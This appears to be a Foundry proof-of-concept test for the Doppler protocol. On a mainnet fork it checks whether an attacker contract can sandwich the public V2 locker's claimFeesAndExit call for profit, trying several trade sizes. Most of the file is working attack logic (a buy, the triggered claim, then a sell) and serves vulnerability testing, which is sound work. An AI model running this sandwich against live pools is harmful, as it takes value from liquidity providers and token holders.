// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

import { Test } from "forge-std/Test.sol";

import { IUniswapV3Factory } from "@v3-core/interfaces/IUniswapV3Factory.sol";
import { IUniswapV3Pool } from "@v3-core/interfaces/IUniswapV3Pool.sol";
import { ISwapRouter } from "@v3-periphery/interfaces/ISwapRouter.sol";
import { TickMath } from "@v4-core/libraries/TickMath.sol";

import { Airlock, CreateParams, ModuleState } from "src/Airlock.sol";
import { TopUpDistributor } from "src/TopUpDistributor.sol";
import { GovernanceFactory } from "src/governance/GovernanceFactory.sol";
import {
    InitData as V3InitData,
    LockableUniswapV3Initializer,
    PoolStatus as V3PoolStatus
} from "src/initializers/LockableUniswapV3Initializer.sol";
import { IGovernanceFactory } from "src/interfaces/IGovernanceFactory.sol";
import { ILiquidityMigrator } from "src/interfaces/ILiquidityMigrator.sol";
import { IPoolInitializer } from "src/interfaces/IPoolInitializer.sol";
import { ITokenFactory } from "src/interfaces/ITokenFactory.sol";
import { IUniswapV2Factory } from "src/interfaces/IUniswapV2Factory.sol";
import { IUniswapV2Router02 } from "src/interfaces/IUniswapV2Router02.sol";
import { UniswapV2MigratorSplit } from "src/migrators/UniswapV2MigratorSplit.sol";
import { DopplerERC20V1Factory } from "src/tokens/DopplerERC20V1Factory.sol";
import { BeneficiaryData } from "src/types/BeneficiaryData.sol";

import { dopplerERC20V1FactoryData, predictDopplerERC20V1Address } from "test/shared/DopplerERC20V1FactoryHelper.sol";

import {
    UNISWAP_V2_FACTORY_MAINNET,
    UNISWAP_V2_ROUTER_MAINNET,
    UNISWAP_V3_FACTORY_MAINNET,
    UNISWAP_V3_ROUTER_MAINNET,
    WETH_MAINNET
} from "test/shared/Addresses.sol";

interface IERC20Minimal {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IWETH9 is IERC20Minimal {
    function deposit() external payable;
}

interface IUniswapV2PairMinimal {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface IUniswapV2LockerMinimal {
    function claimFeesAndExit(address pool) external;
}

contract LockerSandwichActor {
    address public immutable weth;
    address public immutable v3Router;
    address public immutable v2Router;

    constructor(address _weth, address _v3Router, address _v2Router) {
        weth = _weth;
        v3Router = _v3Router;
        v2Router = _v2Router;
    }

    receive() external payable { }

    function wrapETH() external payable {
        IWETH9(weth).deposit{ value: msg.value }();
    }

    function buyAssetToMoveV3Tick(
        address asset,
        uint24 fee,
        bool isToken0,
        int24 targetTick,
        int24 tickSpacing,
        uint256 amountIn
    ) public returns (uint256 assetOut) {
        IERC20Minimal(weth).approve(v3Router, type(uint256).max);

        int24 limitTick = isToken0 ? targetTick + tickSpacing : targetTick - tickSpacing;

        assetOut = ISwapRouter(v3Router)
            .exactInputSingle(
                ISwapRouter.ExactInputSingleParams({
                tokenIn: weth,
                tokenOut: asset,
                fee: fee,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: TickMath.getSqrtPriceAtTick(limitTick)
            })
            );
    }

    function buyAssetFromV2(address asset, uint256 wethIn) public returns (uint256 assetOut) {
        IERC20Minimal(weth).approve(v2Router, type(uint256).max);

        address[] memory path = new address[](2);
        path[0] = weth;
        path[1] = asset;

        uint256 beforeBal = IERC20Minimal(asset).balanceOf(address(this));

        IUniswapV2Router02(v2Router).swapExactTokensForTokens(wethIn, 0, path, address(this), block.timestamp);

        uint256 afterBal = IERC20Minimal(asset).balanceOf(address(this));
        assetOut = afterBal - beforeBal;
    }

    function sellAllAssetToV2(address asset) public returns (uint256 wethOut) {
        uint256 assetBalance = IERC20Minimal(asset).balanceOf(address(this));
        if (assetBalance == 0) return 0;

        IERC20Minimal(asset).approve(v2Router, type(uint256).max);

        address[] memory path = new address[](2);
        path[0] = asset;
        path[1] = weth;

        uint256 beforeBal = IERC20Minimal(weth).balanceOf(address(this));

        IUniswapV2Router02(v2Router).swapExactTokensForTokens(assetBalance, 0, path, address(this), block.timestamp);

        uint256 afterBal = IERC20Minimal(weth).balanceOf(address(this));
        wethOut = afterBal - beforeBal;
    }
}

contract V2LockerClaimSandwichPoC is Test {
    Airlock internal airlock;
    DopplerERC20V1Factory internal tokenFactory;
    GovernanceFactory internal governanceFactory;
    LockableUniswapV3Initializer internal initializer;
    TopUpDistributor internal topUpDistributor;
    UniswapV2MigratorSplit internal v2Migrator;

    uint24 internal constant V3_FEE = 100;

    int24 internal constant TICK_LOWER = -60;
    int24 internal constant TICK_UPPER = 0;

    uint256 internal constant INITIAL_SUPPLY = 10 ether;
    uint256 internal constant TOKENS_ON_CURVE = 10 ether;
    uint256 internal constant MAX_SHARE_TO_BE_SOLD = 500_000_000_000_000_000; // 50%

    uint256 internal constant MIGRATION_BUYER_CAPITAL = 50 ether;
    uint256 internal constant ATTACKER_CAPITAL = 30 ether;

    address internal asset;
    address internal v3Pool;
    address internal v2Pool;
    address internal v2Locker;
    bool internal assetIsToken0;
    int24 internal farTick;
    int24 internal tickSpacing;

    bool internal bestSet;
    int256 internal bestPnl;
    uint256 internal bestInput;
    uint256 internal bestWethOut;
    uint256 internal bestAssetBought;

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_MAINNET_RPC_URL"), 21_093_509);

        airlock = new Airlock(address(this));
        tokenFactory = new DopplerERC20V1Factory(address(airlock));
        governanceFactory = new GovernanceFactory(address(airlock));

        initializer = new LockableUniswapV3Initializer(address(airlock), IUniswapV3Factory(UNISWAP_V3_FACTORY_MAINNET));

        topUpDistributor = new TopUpDistributor(address(airlock));

        v2Migrator = new UniswapV2MigratorSplit(
            address(airlock), IUniswapV2Factory(UNISWAP_V2_FACTORY_MAINNET), topUpDistributor, WETH_MAINNET
        );

        v2Locker = address(v2Migrator.locker());

        address[] memory modules = new address[](4);
        modules[0] = address(tokenFactory);
        modules[1] = address(governanceFactory);
        modules[2] = address(initializer);
        modules[3] = address(v2Migrator);

        ModuleState[] memory states = new ModuleState[](4);
        states[0] = ModuleState.TokenFactory;
        states[1] = ModuleState.GovernanceFactory;
        states[2] = ModuleState.PoolInitializer;
        states[3] = ModuleState.LiquidityMigrator;

        airlock.setModuleState(modules, states);
    }

    function test_publicV2LockerClaimCanBeSandwiched() public {
        _createPoolAndCacheState();
        require(!assetIsToken0, "targeted test expects asset token1");

        _migrateToV2();

        emit log_string("========== V2 AFTER MIGRATION ==========");
        emit log_named_address("asset", asset);
        emit log_named_address("v2Pool", v2Pool);
        emit log_named_address("v2Locker", v2Locker);
        _logV2Reserves();
        emit log_named_uint("lockerLP", IUniswapV2PairMinimal(v2Pool).balanceOf(v2Locker));

        vm.warp(block.timestamp + 366 days);

        _testSandwichInput(0.01 ether);
        _testSandwichInput(0.05 ether);
        _testSandwichInput(0.1 ether);
        _testSandwichInput(0.25 ether);
        _testSandwichInput(0.5 ether);
        _testSandwichInput(1.0 ether);
        _testSandwichInput(2.0 ether);
        _testSandwichInput(4.0 ether);
        _testSandwichInput(8.0 ether);

        emit log_string("========== BEST OBSERVED ==========");
        emit log_named_decimal_uint("bestInput_WETH", bestInput, 18);
        emit log_named_decimal_uint("bestAssetBought", bestAssetBought, 18);
        emit log_named_decimal_uint("bestWethOut", bestWethOut, 18);
        emit log_named_int("bestPnl_raw", bestPnl);

        if (bestPnl > 0) {
            emit log_named_string("BEST_PROFITABLE", "YES");
            emit log_named_decimal_uint("bestProfit_WETH", uint256(bestPnl), 18);
        } else {
            emit log_named_string("BEST_PROFITABLE", "NO");
            emit log_named_decimal_uint("bestLoss_WETH", uint256(-bestPnl), 18);
        }

        assertTrue(bestSet, "no candidate executed");
    }

    function _testSandwichInput(uint256 wethInput) internal {
        if (wethInput > ATTACKER_CAPITAL) return;

        uint256 snap = vm.snapshotState();

        LockerSandwichActor attacker = _newFundedActor(ATTACKER_CAPITAL);

        uint256 wethStart = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));

        uint256 assetBought = attacker.buyAssetFromV2(asset, wethInput);

        IUniswapV2LockerMinimal(v2Locker).claimFeesAndExit(v2Pool);

        uint256 wethOut = attacker.sellAllAssetToV2(asset);
        uint256 wethEnd = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));

        int256 pnl = int256(wethEnd) - int256(wethStart);

        vm.revertToState(snap);

        emit log_string("========== CLAIM SANDWICH CANDIDATE ==========");
        emit log_named_decimal_uint("wethInput", wethInput, 18);
        emit log_named_decimal_uint("assetBought", assetBought, 18);
        emit log_named_decimal_uint("wethOutAfterClaim", wethOut, 18);
        emit log_named_int("pnl_raw", pnl);

        if (pnl > 0) {
            emit log_named_string("PROFITABLE_CANDIDATE", "YES");
            emit log_named_decimal_uint("profit_WETH", uint256(pnl), 18);
        } else {
            emit log_named_string("PROFITABLE_CANDIDATE", "NO");
            emit log_named_decimal_uint("loss_WETH", uint256(-pnl), 18);
        }

        if (!bestSet || pnl > bestPnl) {
            bestSet = true;
            bestPnl = pnl;
            bestInput = wethInput;
            bestWethOut = wethOut;
            bestAssetBought = assetBought;
        }
    }

    function _migrateToV2() internal {
        LockerSandwichActor buyer = _newFundedActor(MIGRATION_BUYER_CAPITAL);

        uint256 input = _findMinimumInputToReachTick(buyer, farTick, MIGRATION_BUYER_CAPITAL);

        buyer.buyAssetToMoveV3Tick(asset, V3_FEE, assetIsToken0, farTick, tickSpacing, input);

        (, int24 tickAfter,,,,,) = IUniswapV3Pool(v3Pool).slot0();

        emit log_string("========== MIGRATION SETUP ==========");
        emit log_named_decimal_uint("migrationBuyerInput_WETH", input, 18);
        emit log_named_int("tickAfter", tickAfter);

        require(tickAfter <= farTick, "not migratable");

        airlock.migrate(asset);
    }

    function _createPoolAndCacheState() internal {
        tickSpacing = IUniswapV3Factory(UNISWAP_V3_FACTORY_MAINNET).feeAmountTickSpacing(V3_FEE);
        require(tickSpacing == 1, "fee 100 not enabled");

        bytes32 salt = _findSaltForAssetToken1(999_999);
        address predictedAsset = predictDopplerERC20V1Address(tokenFactory, salt);

        CreateParams memory params = CreateParams({
            initialSupply: INITIAL_SUPPLY,
            numTokensToSell: TOKENS_ON_CURVE,
            numeraire: WETH_MAINNET,
            tokenFactory: ITokenFactory(tokenFactory),
            tokenFactoryData: dopplerERC20V1FactoryData(
                "V2 Locker Sandwich PoC", "VLSP", "TOKEN_URI", 0, 0, address(0), new address[](0)
            ),
            governanceFactory: IGovernanceFactory(governanceFactory),
            governanceFactoryData: abi.encode("V2 Locker Sandwich PoC", 7200, 50_400, 0),
            poolInitializer: IPoolInitializer(initializer),
            poolInitializerData: abi.encode(
                V3InitData({
                    fee: V3_FEE,
                    tickLower: TICK_LOWER,
                    tickUpper: TICK_UPPER,
                    numPositions: 1,
                    maxShareToBeSold: MAX_SHARE_TO_BE_SOLD,
                    beneficiaries: new BeneficiaryData[](0)
                })
            ),
            liquidityMigrator: ILiquidityMigrator(v2Migrator),
            liquidityMigratorData: abi.encode(address(0), uint256(0)),
            integrator: address(0),
            salt: salt
        });

        (address createdAsset, address createdPool,,,) = airlock.create(params);

        asset = createdAsset;
        v3Pool = createdPool;

        require(asset == predictedAsset, "asset mismatch");

        v2Pool = IUniswapV2Factory(UNISWAP_V2_FACTORY_MAINNET).getPair(asset, WETH_MAINNET);
        require(v2Pool != address(0), "v2 pool not created");

        (
            address stateAsset,
            address stateNumeraire,
            int24 storedTickLower,
            int24 storedTickUpper,,,
            V3PoolStatus status
        ) = initializer.getState(v3Pool);

        require(stateAsset == asset, "bad state asset");
        require(stateNumeraire == WETH_MAINNET, "bad state numeraire");
        require(status == V3PoolStatus.Initialized, "pool not initialized");

        assetIsToken0 = asset == IUniswapV3Pool(v3Pool).token0();
        farTick = assetIsToken0 ? storedTickUpper : storedTickLower;
    }

    function _findMinimumInputToReachTick(
        LockerSandwichActor actor,
        int24 targetTick,
        uint256 maxCapital
    ) internal returns (uint256 minimumInput) {
        uint256 high = 1 wei;

        for (uint256 i; i < 128; ++i) {
            if (_reachesTick(actor, targetTick, high)) {
                break;
            }

            require(high <= maxCapital / 2, "maxCapital too low for target tick");
            high *= 2;
        }

        uint256 low = 1;

        for (uint256 i; i < 72; ++i) {
            uint256 mid = (low + high) / 2;

            if (_reachesTick(actor, targetTick, mid)) {
                high = mid;
            } else {
                low = mid + 1;
            }
        }

        minimumInput = high;
    }

    function _reachesTick(LockerSandwichActor actor, int24 targetTick, uint256 amountIn) internal returns (bool) {
        uint256 snap = vm.snapshotState();

        actor.buyAssetToMoveV3Tick(asset, V3_FEE, assetIsToken0, targetTick, tickSpacing, amountIn);

        (, int24 tickAfter,,,,,) = IUniswapV3Pool(v3Pool).slot0();

        vm.revertToState(snap);

        if (assetIsToken0) {
            return tickAfter >= targetTick;
        }

        return tickAfter <= targetTick;
    }

    function _newFundedActor(uint256 amount) internal returns (LockerSandwichActor actor) {
        actor = new LockerSandwichActor(WETH_MAINNET, UNISWAP_V3_ROUTER_MAINNET, UNISWAP_V2_ROUTER_MAINNET);

        vm.deal(address(actor), amount);
        actor.wrapETH{ value: amount }();
    }

    function _findSaltForAssetToken1(uint256 start) internal view returns (bytes32) {
        for (uint256 i; i < 10_000; ++i) {
            bytes32 salt = bytes32(start + i);
            address predicted = predictDopplerERC20V1Address(tokenFactory, salt);

            if (predicted > WETH_MAINNET) {
                return salt;
            }
        }

        revert("no token1 salt found");
    }

    function _logV2Reserves() internal {
        IUniswapV2PairMinimal pair = IUniswapV2PairMinimal(v2Pool);

        (uint112 reserve0, uint112 reserve1,) = pair.getReserves();

        emit log_named_address("v2Token0", pair.token0());
        emit log_named_address("v2Token1", pair.token1());
        emit log_named_decimal_uint("v2Reserve0", uint256(reserve0), 18);
        emit log_named_decimal_uint("v2Reserve1", uint256(reserve1), 18);
        emit log_named_uint("v2TotalSupply", pair.totalSupply());
    }
}
